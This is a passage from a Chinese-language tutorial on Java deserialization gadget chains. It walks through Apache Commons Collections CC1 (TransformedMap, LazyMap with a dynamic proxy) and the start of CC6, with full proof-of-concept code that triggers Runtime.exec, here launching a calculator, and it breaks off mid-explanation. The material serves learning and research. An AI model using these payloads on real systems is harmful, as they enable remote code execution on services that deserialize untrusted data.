首先是`URLStreamHandler handler = new SilentURLStreamHandler()`，他是用来避免在payload 构造阶段就提前触发 DNS（因为 `URL` 一被构造，就有可能解析域名）；接着是`HashMap ht = new HashMap()`，他是用来创建`HashMap`对象的；然后是`URL u = new URL(null, url, handler)`，这个代码创建了一个 `URL` 对象 `u`，但因为用了自定义 handler，所以这时候还不会触发 DNS；接着有一个很关键的步骤，就是`ht.put(u, url)`，我们看到他的实现：

![](./images/26.webp)

这里就续上了，put其实就是调用了putVal，他把我们之前生成的 URL 对象作为 key 放入 HashMap，为了保证反序列化时再次触发 hashCode，我们手动把hashCode重置成了 -1。

最后来一个老图重偷，再贴一次huamang哥哥的思维导图：

![](./images/27.webp)

# CommonsCollections1

CC链想打通需要CommonsCollections <= 3.2.1以及低版本的JDK，我用的是和上面一样的环境，下载链接：<https://archive.apache.org/dist/commons/collections/binaries/>，接着导入这个jar

先在项目的同目录创建一个lib目录方便管理

![](./images/28.webp)

然后把下好的jar放到lib里，接着点击File，再点这个Project Structure

![](./images/29.webp)

选择modules，再选择Add

![](./images/30.webp)

选择第一个，那个JARs选项，然后选择我们的lib目录就好了

![](./images/31.webp)

![](./images/32.webp)

## 简单Demo

接着我们来试试P神给出的最简单的CC1 payload：

```
package com.CC;

import org.apache.commons.collections.Transformer;
import org.apache.commons.collections.functors.ChainedTransformer;
import org.apache.commons.collections.functors.ConstantTransformer;
import org.apache.commons.collections.functors.InvokerTransformer;
import org.apache.commons.collections.map.TransformedMap;

import java.util.HashMap;
import java.util.Map;

public class easycc1 {
    public static void main(String[] args) throws Exception {
        Transformer[] transformers = new Transformer[]{
                new ConstantTransformer(Runtime.getRuntime()),
                new InvokerTransformer("exec", new Class[]{String.class}, new Object[]{"calc.exe"}),
        };
        Transformer transformerChain = new ChainedTransformer(transformers);
        Map innerMap = new HashMap();
        Map outerMap = TransformedMap.decorate(innerMap, null, transformerChain);
        outerMap.put("test", "xxxx");
    }
}
```

![](./images/33.webp)

我去！我电脑怎么又弹计算器了！

上面的代码涉及了几个接口和类，我们来看看：

### Transformer 和 TransformedMap

`Transformer` 是 Apache Commons Collections（3.x）提供的一个接口，用来对输入对象进行转换，返回转换后的对象，接口定义大概长这样：

```
public interface Transformer {
    Object transform(Object input);
}
```

`TransformedMap` 是一个 Map 的“装饰器”——它包装一个已有的 `Map`，并在你执行 `put()` 操作时自动调用 Transformer 对 key 和 value 做转换，比如我们可以对 key 进行大写转换或者对 value 进行某种格式化或类型转换等等。

下面是一个代码示例：

```
package com.CC;

import org.apache.commons.collections.Transformer;
import org.apache.commons.collections.map.TransformedMap;

import java.util.HashMap;
import java.util.Map;

public class Example_1 {
    public static void main(String[] args) {
        // 原始Map（未被装饰）
        Map normalMap = new HashMap();
        normalMap.put("name", 123);
        normalMap.put("city", "beijing");
        System.out.println("未使用TransformedMap的结果：");
        System.out.println(normalMap);
        // 输出: {name=123, city=beijing}

        // 定义Key转换器：转大写
        Transformer keyTransformer = new Transformer() {
            public Object transform(Object input) {
                return input.toString().toUpperCase();
            }
        };

        // 定义Value转换器：加后缀
        Transformer valueTransformer = new Transformer() {
            public Object transform(Object input) {
                return input.toString() + "_suffix";
            }
        };

        // 创建一个新的Map并应用装饰器
        Map rawMap = new HashMap();  // 被装饰的Map
        Map transformedMap = TransformedMap.decorate(rawMap, keyTransformer, valueTransformer);

        transformedMap.put("name", 123);
        transformedMap.put("city", "beijing");

        System.out.println("\n使用TransformedMap之后的结果：");
        System.out.println(rawMap);
        // 输出: {NAME=123_suffix, CITY=beijing_suffix}
    }
}
```

![](./images/34.webp)

通过定义一个Key转换器和Value转换器，我们成功实现了让Key转大写以及Value后面加后缀的功能。

### ConstantTransformer

ConstantTransformer是实现了Transformer接⼝的⼀个类，也是一个返回固定值的转换器，无论输入什么，始终返回一个固定值，常用于返回某个类的 `Class` 对象、反射对象等，作⽤其实就是包装任意⼀个对象，在执⾏回调时返回这个对象，进⽽⽅便后续操作：

```
public class ConstantTransformer implements Transformer {
    private final Object iConstant;

    public ConstantTransformer(Object constantToReturn) {
        iConstant = constantToReturn;
    }

    public Object transform(Object input) {
        return iConstant;
    }
}
```

比如 `new ConstantTransformer(Runtime.class)`，调用 `.transform(anything)` 就会返回 `Runtime.class`

### InvokerTransformer

`InvokerTransformer` 也是 `Transformer` 接口的一个实现，作用就是：给定方法名和参数，通过 Java 反射机制调用对象的某个方法：

```
public class InvokerTransformer implements Transformer, Serializable {
    private final String iMethodName;
    private final Class[] iParamTypes;
    private final Object[] iArgs;

    public InvokerTransformer(String methodName, Class[] paramTypes, Object[] args) {
        iMethodName = methodName;
        iParamTypes = paramTypes;
        iArgs = args;
    }

    public Object transform(Object input) {
        try {
            Method method = input.getClass().getMethod(iMethodName, iParamTypes);
            return method.invoke(input, iArgs);
        } catch (Exception e) {
            throw new FunctorException("InvokerTransformer failed", e);
        }
    }
}
```

实例化他的时候需要传入三个参数，第一个参数是待执行的方法名，第二个参数是函数参数的类型，第三个参数是传给该函数的参数，比如下面的例子：

```
package com.CC;

import org.apache.commons.collections.Transformer;
import org.apache.commons.collections.functors.InvokerTransformer;

public class Example_2 {
    public static void main(String[] args) {
        // 创建一个 InvokerTransformer，调用 toUpperCase 方法，无参数
        Transformer transformer = new InvokerTransformer(
                "toUpperCase",
                null,
                null
        );

        Object result = transformer.transform("taffy");
        System.out.println(result); // 输出：TAFFY
    }
}
```

![](./images/35.webp)

这里我们就利用`InvokerTransformer` 通过反射调用了一次toUpperCase方法，把小写的taffy转成了大写的TAFFY

### ChainedTransformer

`ChainedTransformer` 实现了 `Transformer` 接口，内部维护一个 `Transformer[]` 数组，依次执行每个 `transform()`，前一个的输出作为后一个的输入：

```
public class ChainedTransformer implements Transformer, Serializable {
    private final Transformer[] iTransformers;

    public ChainedTransformer(Transformer[] transformers) {
        iTransformers = transformers;
    }

    public Object transform(Object input) {
        Object result = input;
        for (int i = 0; i < iTransformers.length; i++) {
            result = iTransformers[i].transform(result);
        }
        return result;
    }
}
```

比如下面的代码：

```
package com.CC;

import org.apache.commons.collections.Transformer;
import org.apache.commons.collections.functors.ChainedTransformer;
import org.apache.commons.collections.functors.InvokerTransformer;

public class Example_3 {
    public static void main(String[] args) {
        Transformer[] transformers = new Transformer[]{
                new InvokerTransformer("toUpperCase", null, null),
                new InvokerTransformer("getClass", null, null),
                new InvokerTransformer("getName", null, null)
        };

        Transformer chained = new ChainedTransformer(transformers);
        Object result = chained.transform("taffy");

        System.out.println(result);  // 输出 java.lang.String
    }
}
```

![](./images/36.webp)

在这里的代码中，我们首先调用 toUpperCase 将字符串变成了大写的TAFFY，接着调用 getClass() 获得 String.class，最后调用 getName() 获得 `"java.lang.String"`。

### 代码分析

现在回到代码我们应该就好理解的多了，第一段的代码：

```
Transformer[] transformers = new Transformer[]{
                new ConstantTransformer(Runtime.getRuntime()),
                new InvokerTransformer("exec", new Class[]{String.class}, new Object[]{"calc.exe"}),
        };
        Transformer transformerChain = new ChainedTransformer(transformers);
```

这里我们其实就是创建了一个 ChainedTransformer 来实现多个 Transformer 之间的连接。首先是一个是ConstantTransformer ，他直接返回了环境里的 Runtime.class ，一个Runtime对象，接着是一个 InvokerTransformer ，他调用了Runtime对象里的exec⽅法（第一个ConstantTransformer返回后我们现在就是Runtime对象了），传入的参数类型是String，具体的参数是calc.exe

不过这个transformerChain只是一系列的回调，我们还需要使用它对innerMap进行包装，使用的就是我们之前提过的`TransformedMap` ，这也是最后这段代码的由来：

```
Map innerMap = new HashMap();
Map outerMap = TransformedMap.decorate(innerMap, null, transformerChain);
```

最后我们通过向Map放入元素触发回调（前文提过，TransformedMap是在put的时候触发的）：

```
outerMap.put("test", "xxxx");
```

不过这个demo里最后的 outerMap 是不能序列化，还有一些其他的问题。

### 如何进行序列化

触发TransformedMap的核心是使用put，手工执行当然无所谓，但是真正反序列化的时候我们还得找到一个类，它在readObject的时候存在写入，这样才能成功执行我们的恶意代码。

#### AnnotationInvocationHandler

这个我们想找的存在写入的类就是sun.reflect.annotation.AnnotationInvocationHandler：

```
 private void readObject(ObjectInputStream var1) throws IOException, ClassNotFoundException {
        var1.defaultReadObject();
        AnnotationType var2 = null;

        try {
            var2 = AnnotationType.getInstance(this.type);
        } catch (IllegalArgumentException var9) {
            throw new InvalidObjectException("Non-annotation type in annotation serial stream");
        }

        Map var3 = var2.memberTypes();
        Iterator var4 = this.memberValues.entrySet().iterator();

        while(var4.hasNext()) {
            Entry var5 = (Entry)var4.next();
            String var6 = (String)var5.getKey();
            Class var7 = (Class)var3.get(var6);
            if (var7 != null) {
                Object var8 = var5.getValue();
                if (!var7.isInstance(var8) && !(var8 instanceof ExceptionProxy)) {
                    var5.setValue((new AnnotationTypeMismatchExceptionProxy(var8.getClass() + "[" + var8 + "]")).setMember((Method)var2.members().get(var6)));
                }
            }
        }

    }
```

核心逻辑就是 Map.Entry<String, Object> memberValue : memberValues.entrySet() 和 memberValue.setValue(…)。这里的memberValue其实是反序列化后得到的Map，也是经过了`TransformedMap`修饰的对象，这里遍历了它的所有元素，并依次设置值，而在 setValue 这里一旦设置值就会触发TransformedMap里注册的 Transform，进而执行代码。

```
Iterator var4 = this.memberValues.entrySet().iterator();
Entry var5 = (Entry)var4.next();
var5.setValue()
```

#### POC构造

这里因为 sun.reflect.annotation.AnnotationInvocationHandler 是内部的类，不能直接使
用new来实例化，因此这里使用反射获取到了它的构造方法，并将其设置成外部可见的，再调用就可以实例化了，然后我们就可以创建一个AnnotationInvocationHandler并且把前面构造的hashmap设置进来。

```
Class clazz = Class.forName("sun.reflect.annotation.AnnotationInvocationHandler");
Constructor construct = clazz.getDeclaredConstructor(Class.class, Map.class);
construct.setAccessible(true);
Object obj = construct.newInstance(Retention.class, outerMap);
```

newInstance这里有两个参数，第二个参数传入的自然就是我们之前创建好的恶意Map，那这个Retention.class是什么呢？我们直接看到AnnotationInvocationHandler的构造方法：

![](./images/37.webp)

可以看到第二个参数是一个Map，而第一个参数是一个Class<? extends Annotation>，也就是说第一个参数必须是Annotation的子类，至于为什么最后选择了 Retention.class呢？过会儿再说(*^_^*)

现在当我们加上序列化的部分，我们的完整代码是：

```
package com.CC;

import org.apache.commons.collections.Transformer;
import org.apache.commons.collections.functors.ChainedTransformer;
import org.apache.commons.collections.functors.ConstantTransformer;
import org.apache.commons.collections.functors.InvokerTransformer;
import org.apache.commons.collections.map.TransformedMap;

import java.io.ByteArrayInputStream;
import java.io.ByteArrayOutputStream;
import java.io.ObjectInputStream;
import java.io.ObjectOutputStream;
import java.lang.annotation.Retention;
import java.lang.reflect.Constructor;
import java.util.HashMap;
import java.util.Map;

public class easycc1 {
    public static void main(String[] args) throws Exception {
        Transformer[] transformers = new Transformer[]{
                new ConstantTransformer(Runtime.getRuntime()),
                new InvokerTransformer("exec", new Class[]{String.class}, new Object[]{"calc.exe"}),
        };

        Transformer transformerChain = new ChainedTransformer(transformers);
        Map innerMap = new HashMap();

        innerMap.put("test", "xxxx");
        Map outerMap = TransformedMap.decorate(innerMap, null, transformerChain);

        Class clazz = Class.forName("sun.reflect.annotation.AnnotationInvocationHandler");
        Constructor construct = clazz.getDeclaredConstructor(Class.class, Map.class);
        construct.setAccessible(true);
        Object obj = construct.newInstance(Retention.class, outerMap);

        ByteArrayOutputStream barr = new ByteArrayOutputStream();
        ObjectOutputStream oos = new ObjectOutputStream(barr);
        oos.writeObject(obj);
        oos.close();

        System.out.println(barr);
        ObjectInputStream ois = new ObjectInputStream(new ByteArrayInputStream(barr.toByteArray()));
        Object o = (Object) ois.readObject();

    }
}
```

很可惜，这个代码是跑不通的：

![](./images/38.webp)

错误原因这里说的也很明显，就是Runtime类是没有实现 java.io.Serializable 接口的，所以不允许被序列
化，因此这里我们需要利用反射，而不是直接使用这个类：

```
Method f = Runtime.class.getMethod("getRuntime");
Runtime r = (Runtime) f.invoke(null);
r.exec("calc.exe");
```

转换一下写法：

```
Transformer[] transformers = new Transformer[]{
                new ConstantTransformer(Runtime.class),
                new InvokerTransformer("getMethod", new Class[]{
                        String.class,
                        Class[].class}, new Object[]{"getRuntime",
                        new Class[0]}),
                new InvokerTransformer("invoke", new Class[]{Object.class,
                        Object[].class}, new Object[]{null, new Object[0]
                }),
                new InvokerTransformer("exec", new Class[]{String.class},
                        new String[]{
                                "calc.exe"}),
        };
```

以前通过ConstantTransformer 获取 Runtime.getRuntime() 得到的是`java.lang.Runtime`对象，无法序列化，现在变成了Runtime.class，是java.lang.Class 对象，Class类有实现Serializable接口，所以可以被序列化，然后我们通过getMethod 和 invoke就能愉快的执行命令了——吗？其实还是不行的：

![](./images/39.webp)

我们看到最初readObject的代码，它的最后其实是有一个判断的，必须保证 if (var7 != null)，那如何保证这个var7不为null呢？回看最初的AnnotationInvocationHandler构造方法：

```
AnnotationInvocationHandler(Class<? extends Annotation> var1, Map<String, Object> var2) {
        Class[] var3 = var1.getInterfaces();
        if (var1.isAnnotation() && var3.length == 1 && var3[0] == Annotation.class) {
            this.type = var1;
            this.memberValues = var2;
        } else {
            throw new AnnotationFormatError("Attempt to create proxy for a non-annotation type.");
        }
    }
```

var1会被赋值给`this.type`，var2会被赋值给`this.memberValues`，而当我们在反序列化的时候，进入readObject方法，执行了这么一段代码：

```
var2 = AnnotationType.getInstance(this.type);
```

我们看到AnnotationType.getInstance，这里我们传入的this.type即是Retention.class：

![](./images/40.webp)

可以看到这里进行了一次new AnnotationType(var0)，我们再看到AnnotationType：

![](./images/41.webp)

这里的var2的值其实就是Retention的方法列表，而Retention其实只有一个value方法：

![](./images/42.webp)

从代码里可以看出来，var2的值最后赋值给了var3，通过一个循环把方法列表var3中的方法取出存在var6，然后用`String var7 = var6.getName()`把方法名存在var7：

![](./images/43.webp)

最后这个this.memberTypes.put(var7, invocationHandlerReturnType(var8))将var7作为键值存入了memberTypes。而在getInstance中可以看出到var2的memberTypes是个HashMap，他的第一个元素的键值就是Retention的方法”value”这个字符串

![](./images/44.webp)

回到readObject，这里var2出来以后，他的memberTypes赋值给了var3，即：

```
Map var3 = var2.memberTypes();
```

继续往下，var6是var5的key，也就是“value”：

```
String var6 = (String)var5.getKey();
```

终于走到var7，最后var7这的代码是：

```
Class var7 = (Class)var3.get(var6);
```

其实就是var7=var3.get(“value”)，而我们var3的键就是value，所以var7不会为null，就执行了我们想要的setValue了，所以最后能跑通的代码里，我们需要给Map中放入一个Key是value的元素：

```
innerMap.put("value", "xxxx");
```

不过这个代码在Java 8u71以前还能跑通，再往后就通不了了，我前面用的环境是8u65：

```
package com.CC;

import org.apache.commons.collections.Transformer;
import org.apache.commons.collections.functors.ChainedTransformer;
import org.apache.commons.collections.functors.ConstantTransformer;
import org.apache.commons.collections.functors.InvokerTransformer;
import org.apache.commons.collections.map.TransformedMap;

import java.io.ByteArrayInputStream;
import java.io.ByteArrayOutputStream;
import java.io.ObjectInputStream;
import java.io.ObjectOutputStream;
import java.lang.annotation.Retention;
import java.lang.reflect.Constructor;
import java.lang.reflect.InvocationHandler;
import java.util.HashMap;
import java.util.Map;

public class easycc1 {
    public static void main(String[] args) throws Exception {
        Transformer[] transformers = new Transformer[]{
                new ConstantTransformer(Runtime.class),
                new InvokerTransformer("getMethod", new Class[]{
                        String.class,
                        Class[].class}, new Object[]{"getRuntime",
                        new Class[0]}),
                new InvokerTransformer("invoke", new Class[]{Object.class,
                        Object[].class}, new Object[]{null, new Object[0]
                }),
                new InvokerTransformer("exec", new Class[]{String.class},
                        new String[]{
                                "calc.exe"}),
        };
        Transformer transformerChain = new ChainedTransformer(transformers);
        Map innerMap = new HashMap();
        innerMap.put("value", "xxxx");
        Map outerMap = TransformedMap.decorate(innerMap, null,
                transformerChain);
        Class clazz =
                Class.forName("sun.reflect.annotation.AnnotationInvocationHandler");
        Constructor construct = clazz.getDeclaredConstructor(Class.class,
                Map.class);
        construct.setAccessible(true);
        InvocationHandler handler = (InvocationHandler)
                construct.newInstance(Retention.class, outerMap);
        ByteArrayOutputStream barr = new ByteArrayOutputStream();
        ObjectOutputStream oos = new ObjectOutputStream(barr);
        oos.writeObject(handler);
        oos.close();
        System.out.println(barr);
        ObjectInputStream ois = new ObjectInputStream(new
                ByteArrayInputStream(barr.toByteArray()));
        Object o = (Object) ois.readObject();
    }
}
```

![](./images/45.webp)

## LazyMap

值得注意的是，上面的代码是只有低版本有效的，导致yso内部其实用的不是这条链子。高版本之后不再直接使用反序列化得到的Map对象，而是新建了一个LinkedHashMap对象，并将原来的键值添加进去，所以后续对Map的操作都是基于这个新的LinkedHashMap对象，而原来我们精心构造的Map不再执行set或put操作，也就不会触发RCE了，因此在yso中选择了LazyMap而不是TransformedMap进行利用。

`LazyMap` 是 Apache Commons Collections 提供的一个装饰器模式的 Map，用于在访问不存在的键时，“懒加载”地计算并插入值。也就是说 LazyMap 其实是 `Map` 的一种特殊实现，当访问某个 key，如果这个 key 不存在，会自动使用一个 `Transformer` 来生成 value，并插入 Map 中，比如下面的代码例子：

```
package com.CC;

import org.apache.commons.collections.Transformer;
import org.apache.commons.collections.functors.ConstantTransformer;
import org.apache.commons.collections.map.LazyMap;

import java.util.HashMap;
import java.util.Map;

public class LazyMapExample {
    public static void main(String[] args) {
        // 创建基础的 map
        Map baseMap = new HashMap();

        // 创建 Transformer，用于生成默认值
        Transformer transformer = new ConstantTransformer("default-value");

        // 创建 LazyMap，访问不存在的 key 时使用 transformer 生成 value
        Map lazyMap = LazyMap.decorate(baseMap, transformer);

        // 正常 put/get
        lazyMap.put("name", "taffy");
        System.out.println(lazyMap.get("name")); // 输出: taffy

        // 访问不存在的 key，会触发 transformer
        System.out.println(lazyMap.get("nonexistent")); // 输出: default-value
    }
}
```

![](./images/46.webp)

可以看到，如果我们访问不存在的key，就触发了我们之前预定设置好的transformer，返回了default-value，是不是有点像php反序列化里的某个魔术方法？也是访问不存在的东西之后进行触发。

因此LazyMap的漏洞触发点和TransformedMap唯一的差别是，TransformedMap是在写入元素的时候执
行transform，而LazyMap是在其get方法中执行的 factory.transform 。其实这也好理解，LazyMap
的作用是“懒加载”，在get找不到值的时候，它会调用 factory.transform 方法去获取一个值：

```
    public Object get(Object key) {
        if (!super.map.containsKey(key)) {
            Object value = this.factory.transform(key);
            super.map.put(key, value);
            return value;
        } else {
            return super.map.get(key);
        }
    }
```

并且这个factory其实是我们可控的：

```
public static Map decorate(Map map, Transformer factory) {
        return new LazyMap(map, factory);
    }

    protected LazyMap(Map map, Transformer factory) {
        super(map);
        if (factory == null) {
            throw new IllegalArgumentException("Factory must not be null");
        } else {
            this.factory = factory;
        }
    }
```

所以我们只需要传入Map和transformerChain就可以构造一个LazyMap：

```
Map lazyMap = LazyMap.decorate(innerMap, transformerChain);
```

不过LazyMap的后续利用稍微复杂一些，sun.reflect.annotation.AnnotationInvocationHandler 的readObject方法中并没有直接调用到 Map 的get方法，而是使用了AnnotationInvocationHandler.invoke()：

![](./images/47.webp)

这里确实使用了一次get，那么现在问题就变成了如何调用这个AnnotationInvocationHandler.invoke()了，而解决这个问题的办法就是对象代理。

## 对象代理

Java 的对象代理机制主要有两种方式：**静态代理** 和 **动态代理**。这两种方式的核心思想是：**通过“代理类”来间接访问“目标对象”**，可以在调用目标对象的方法时加入一些增强逻辑，比如权限校验、日志记录、事务管理等。

动态代理就是在运行时，动态地生成某个接口的实现类对象，并实现它的方法逻辑。而不像平时那样手动写类去 `implements` 接口，我们通过代码“即时”构造出这个实现类——这就叫动态。

首先，我们需要实现一个接口（这是一个抽象类型，是抽象方法的集合，接口通常以interface来声明。一个类通过继承接口的方式，从而来继承接口的抽象方法）：

```
interface Service {
    void doSomething();
}
```

接着我们需要定义一个 InvocationHandler，这个类是干活的“幕后黑手”，所有的方法调用都会走到这里，然后我们可以控制是直接执行、做点额外处理、甚至不执行：

```
class MyHandler implements InvocationHandler {
    private final Object target;

    public MyHandler(Object target) {
        this.target = target;
    }

    public Object invoke(Object proxy, Method method, Object[] args) throws Throwable {
        System.out.println("调用前：" + method.getName());
        Object result = method.invoke(target, args);
        System.out.println("调用后：" + method.getName());
        return result;
    }
}
```

然后我们需要使用 Proxy.newProxyInstance() 生成代理对象，它会生成一个实现了 Service 接口的匿名类对象，并把调用都交给提供的 handler 来处理

```
Service proxy = (Service) Proxy.newProxyInstance(
    Service.class.getClassLoader(),      // 1. 接口的类加载器
    new Class[]{Service.class},          // 2. 接口数组（至少要传一个）
    new MyHandler(new RealService())     // 3. InvocationHandler，告诉代理对象怎么做事
);
```

最后，我们只需要使用代理对象像平时一样调用方法即可，而此时实际上走进了 `MyHandler.invoke()` 方法：

```
proxy.doSomething();
```

总而言之，动态代理的本质是：通过 `Proxy` 在运行时创建一个实现接口的匿名类，并把对接口方法的调用转发给 InvocationHandler 实例的 `invoke()` 方法。

```
package com.CC;

import java.lang.reflect.InvocationHandler;
import java.lang.reflect.Method;
import java.lang.reflect.Proxy;

interface Service {
    void doSomething();
}

class RealService implements Service {
    public void doSomething() {
        System.out.println("真正的服务执行了");
    }
}

class MyHandler implements InvocationHandler {
    private final Object target;

    public MyHandler(Object target) {
        this.target = target;
    }

    public Object invoke(Object proxy, Method method, Object[] args) throws Throwable {
        System.out.println("调用前：" + method.getName());
        Object result = method.invoke(target, args);
        System.out.println("调用后：" + method.getName());
        return result;
    }
}

public class DynamicProxy_Example {
    public static void main(String[] args) {
        Service proxy = (Service) Proxy.newProxyInstance(
                Service.class.getClassLoader(),      // 1. 接口的类加载器
                new Class[]{Service.class},          // 2. 接口数组（至少要传一个）
                new MyHandler(new RealService())     // 3. InvocationHandler，告诉代理对象怎么做事
        );

        proxy.doSomething();  // 实际调用代理对象的方法
    }
}
```

![](./images/48.webp)

## 使用LazyMap构造利用链

回到源码，sun.reflect.annotation.AnnotationInvocationHandler 其实就是一个InvocationHandler，我们如果用AnnotationInvocationHandler去代理我们设计好的Map的话，那么这个Map执行任意的方法都会走invoke从而触发get，从而走我们的链子触发RCE：

![](./images/49.webp)

事实上我们只需要稍微修改一下上一节给出的代码，首先用LazyMap替换TransformedMap：

```
Map outerMap = LazyMap.decorate(innerMap, transformerChain);
```

接着对sun.reflect.annotation.AnnotationInvocationHandler进行Proxy：

```
Class clazz = Class.forName("sun.reflect.annotation.AnnotationInvocationHandler");
        Constructor construct = clazz.getDeclaredConstructor(Class.class, Map.class);
        construct.setAccessible(true);
        InvocationHandler handler = (InvocationHandler) construct.newInstance(Retention.class, outerMap);
        Map proxyMap = (Map) Proxy.newProxyInstance(Map.class.getClassLoader(), new Class[]{Map.class}, handler);
```

但就算Proxy完我们也不能直接进行序列化，因为我们的入口点是sun.reflect.annotation.AnnotationInvocationHandler#readObject，还要用AnnotationInvocationHandler对这个proxyMap进行包裹：

```
handler = (InvocationHandler) construct.newInstance(Retention.class,
proxyMap);
```

现在的代码如下：

```
package com.CC;

import org.apache.commons.collections.Transformer;
import org.apache.commons.collections.functors.ChainedTransformer;
import org.apache.commons.collections.functors.ConstantTransformer;
import org.apache.commons.collections.functors.InvokerTransformer;
import org.apache.commons.collections.map.LazyMap;

import java.io.ByteArrayInputStream;
import java.io.ByteArrayOutputStream;
import java.io.ObjectInputStream;
import java.io.ObjectOutputStream;
import java.lang.annotation.Retention;
import java.lang.reflect.Constructor;
import java.lang.reflect.InvocationHandler;
import java.lang.reflect.Proxy;
import java.util.HashMap;
import java.util.Map;

public class easycc1 {
    public static void main(String[] args) throws Exception {
        Transformer[] transformers = new Transformer[]{
                new ConstantTransformer(Runtime.class),
                new InvokerTransformer("getMethod", new Class[]{
                        String.class,
                        Class[].class}, new Object[]{"getRuntime",
                        new Class[0]}),
                new InvokerTransformer("invoke", new Class[]{Object.class,
                        Object[].class}, new Object[]{null, new Object[0]
                }),
                new InvokerTransformer("exec", new Class[]{String.class},
                        new String[]{
                                "calc.exe"}),
        };

        Transformer transformerChain = new ChainedTransformer(transformers);
        Map innerMap = new HashMap();

//        innerMap.put("value", "xxxx");
//        Map outerMap = TransformedMap.decorate(innerMap, null, transformerChain);
//
//        Class clazz = Class.forName("sun.reflect.annotation.AnnotationInvocationHandler");
//        Constructor construct = clazz.getDeclaredConstructor(Class.class, Map.class);
//        construct.setAccessible(true);
//        Object obj = construct.newInstance(Retention.class, outerMap);
        Map outerMap = LazyMap.decorate(innerMap, transformerChain);
        Class clazz = Class.forName("sun.reflect.annotation.AnnotationInvocationHandler");
        Constructor construct = clazz.getDeclaredConstructor(Class.class, Map.class);
        construct.setAccessible(true);
        InvocationHandler handler = (InvocationHandler) construct.newInstance(Retention.class, outerMap);
        Map proxyMap = (Map) Proxy.newProxyInstance(Map.class.getClassLoader(), new Class[]{Map.class}, handler);
        handler = (InvocationHandler) construct.newInstance(Retention.class, proxyMap);

        ByteArrayOutputStream barr = new ByteArrayOutputStream();
        ObjectOutputStream oos = new ObjectOutputStream(barr);
        oos.writeObject(handler);
        oos.close();

        System.out.println(barr);
        ObjectInputStream ois = new ObjectInputStream(new ByteArrayInputStream(barr.toByteArray()));
        Object o = (Object) ois.readObject();

    }
}
```

![](./images/50.webp)

在高版本的AnnotationInvocationHandler里的方法readObject中，我们传入的Map不会再执行set或put操作，因此该链子还是没用了，我们现在的Gadget如下（readObject里有一步对我们的LazyMap进行了entrySet，而经过对象代理后，对LazyMap的任何方法调用都会走AnnotationInvocationHandler的invoke，继而触发get查询为空，最后触发LazyMap的transform执行恶意代码，整个过程最后就串起来了）：

```
ObjectInputStream.readObject()
			AnnotationInvocationHandler.readObject()
				Map(Proxy).entrySet()
					AnnotationInvocationHandler.invoke()
						LazyMap.get()
							ChainedTransformer.transform()
								ConstantTransformer.transform()
								InvokerTransformer.transform()
									Method.invoke()
										Class.getMethod()
								InvokerTransformer.transform()
									Method.invoke()
										Runtime.getRuntime()
								InvokerTransformer.transform()
									Method.invoke()
										Runtime.exec()
```

# CommonsCollections6

上面说到，在8u71之后AnnotationInvocationHandler#readObject的逻辑发生了变化，不再对我们传入的Map进行set或者put，导致我们之前的链子打不通了，那么如何在高版本下解决这个问题呢？我们来看看p神给出的简化版gadget：

![](./images/51.webp)

我们主要看从开始到LazyMap.get()的部分，因为后面的过程和CC1的链子其实是一样的，想要在高版本下实现RCE的思路其实也比较明显，就是找到一个能触发LazyMap.get()的地方，上一章里我们是通过动态代理，从 `AnnotationInvocationHandler.readObject` 到 `this.memberValues.entrySet()` 再到 `AnnotationInvocationHandler.invoke()` 最后触发的这个invoke里的get。而在高版本下，我们的解决办法是走 `org.apache.commons.collections.keyvalue.TiedMapEntry.getValue`：

![](./images/52.webp)

在实例化的时候我们可以直接控制他的map和key，而getValue这里直接调用了 `this.map.get(this.key)`，可谓非常舒服。而再回头看，他的 `hashCode` 方法又执行了 `this.getValue()` ：

![](./images/53.webp)

那么哪里调用了这个 `TiedMapEntry#hashCode` 呢，gadget里是选择了 `HashMap.hash()`，是不是有点眼熟，这个其实在URLDNS里出现过，HashMap的readobject里调用了hash，就是那行 `putVal(hash(key), key, value, false, false)`，而 `HashMap.hash()` 触发了 `key.hashCode()`：

![](./images/54.webp)

所以现在思路非常清晰了，我们只要在这里控制 key 为 TiedMapEntry ，整个链子就又串起来了。

首先，我们来创建一个恶意Map：

```
Transformer[] transformers = new Transformer[] {
        new ConstantTransformer(Runtime.class),
        new InvokerTransformer("getMethod", new Class[] {String.class, Class[].class }, new Object[] { "getRuntime", new Class[0] }),
        new InvokerTransformer("invoke", new Class[] { Object.class, Object[].class }, new Object[] { null, new Object[0]}),
        new InvokerTransformer("exec", new Class[] { String.class }, new String[] {"calc.exe" }),
};
Transformer transformerChain = new ChainedTransformer(transformers);
Map innerMap = new HashMap();
Map outerMap = LazyMap.decorate(innerMap, transformerChain);
```

稍微不同的是，为了避免本地调试时就出现命令执行，这里我们需要先使用一个人畜无害的 `fakeTransformers`，等最后生成payload的时候再把真的`Transformers`写进去，因此现在代码长这样：

```
Transformer[] faketransformer = new Transformer[]{new ChainedTransformer(new Transformer[]{ new ConstantTransformer(1) })};

        Transformer[] transformers = new Transformer[] {
                new ConstantTransformer(Runtime.class),
                new InvokerTransformer("getMethod", new Class[] {
                        String.class, Class[].class }, new Object[] {
                        "getRuntime", new Class[0] }),
                new InvokerTransformer("invoke", new Class[] {
                        Object.class, Object[].class }, new Object[] {
                        null, new Object[0] }),
                new InvokerTransformer("exec",
                        new Class[] { String.class }, new String[]{"/System/Applications/Calculator.app/Contents/MacOS/Calculator"}),
                new ConstantTransformer(1) };

// 传入fake防止序列化时执行
        Transformer transformerChain = new ChainedTransformer(faketransformer);
        Map innerMap = new HashMap();
        Map outerMap = LazyMap.decorate(innerMap, transformerChain);
```

接着我们将这个恶意outerMap作为 TiedMapEntry 的map属性：

```
TiedMapEntry tme = new TiedMapEntry(outerMap, "keykey");
```

然后为了调用`TiedMapEntry#hashCode()`，我们还需要将tme作为一个全新的HashMap的key：

```
Map expMap = new HashMap();
expMap.put(tme, "valuevalue");
```

最后，设置真正的 transformers ，将这个 expMap进行序列化，

```
Field f = ChainedTransformer.class.getDeclaredField("iTransformers");
f.setAccessible(true);
f.set(transformerChain, transformers);

ByteArrayOutputStream barr = new ByteArrayOutputStream();
ObjectOutputStream oos = new ObjectOutputStream(barr);
oos.writeObject(expMap);
oos.close();
```

不过现在这个代码其实还是跑不通的，因为`expMap.put(tme, "valuevalue")`这句代码其实也触发了一次`hash`，具体而言触发的是 `hash(key)`，毕竟我们的`expMap`也是一个HashMap，导致LazyMap的链子此时其实提前调用了一遍，而且因为当时使用的还是 faketransformer ，所以也没有执行代码，解决办法也很简单，把这个key移除了让他触发不了即可（注意，这里 `expMap` 触发的是 tme 的key，而 tme 的key是”keykey”，调用TiedMapEntry的构造函数时，第一个参数是Map，这里是我们的恶意Map，而第二个参数是key，即”keykey”）：

```
